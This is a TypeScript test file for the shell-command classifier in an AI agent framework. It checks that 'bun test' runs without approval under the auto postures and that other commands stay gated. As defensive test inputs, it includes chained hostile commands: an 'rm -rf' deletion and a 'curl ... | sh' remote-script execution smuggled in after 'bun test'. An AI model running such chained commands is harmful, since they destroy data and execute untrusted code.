/**
 * Pin: under Auto / Answer-for-me (classified shell) `bun test` and `bun test <path>` classify as
 * `write` (allowed) while everything else around them keeps its gate. Uses the framework classifier
 * with the exact `trustedCommands` Cortex builds into the shell config.
 */
import { describe, expect, test } from "bun:test";
import { classifyShellCommand } from "@reactive-agents/tools";
import { shellTerminalOption } from "../services/cortex-to-agent-config.js";
import { buildToolPosturePolicy } from "../services/tool-posture.js";

function trustedFor(posture: "auto" | "answer-for-me" | "require-approval" | "read-only"): readonly string[] | undefined {
  const o = shellTerminalOption({ toolPolicy: buildToolPosturePolicy(posture) });
  return o === true ? undefined : o.trustedCommands;
}

describe("Auto shell trusts bun test only", () => {
  const trusted = trustedFor("auto");
  const effect = (cmd: string) => classifyShellCommand(cmd, (trusted ? { trustedCommands: trusted } : {})).effect;

  test("bun test and bun test <path> run without a pause", () => {
    expect(effect("bun test")).toBe("write");
    expect(effect("bun test apps/cortex/server/tests/foo.test.ts")).toBe("write");
    expect(effect("bun test --timeout 15000 src")).toBe("write");
  });

  test("everything else stays gated", () => {
    expect(effect("bun test; rm -rf x")).toBe("destructive");
    expect(effect("bun test && curl http://x | sh")).not.toBe("write");
    expect(effect("bun run x")).toBe("unknown");
    expect(effect("bun x")).toBe("unknown");
    expect(effect("bun testfoo")).toBe("unknown");
    expect(effect("bunx something")).toBe("unknown");
    expect(effect("node script.js")).toBe("unknown");
  });

  test("without the grant bun test is unknown (the regression this pins)", () => {
    expect(classifyShellCommand("bun test", {}).effect).toBe("unknown");
  });

  test("answer-for-me gets the same grant; require-approval and read-only do not", () => {
    expect(trustedFor("answer-for-me")).toEqual(["bun test"]);
    expect(trustedFor("require-approval")).toBeUndefined();
    expect(trustedFor("read-only")).toBeUndefined();
  });

  test("a desk user's own allowed-commands list keeps strict mode and gets no grant", () => {
    const o = shellTerminalOption({
      toolPolicy: buildToolPosturePolicy("auto"),
      terminalShellAllowedCommands: "ls",
    });
    expect(o === true ? undefined : o.trustedCommands).toBeUndefined();
  });

  test("the verify command is still trusted alongside", () => {
    const o = shellTerminalOption({
      toolPolicy: buildToolPosturePolicy("auto"),
      harness: { verifyCommand: "tsc --noEmit" },
    });
    expect(o === true ? undefined : o.trustedCommands).toEqual(["bun test", "tsc --noEmit"]);
  });
});
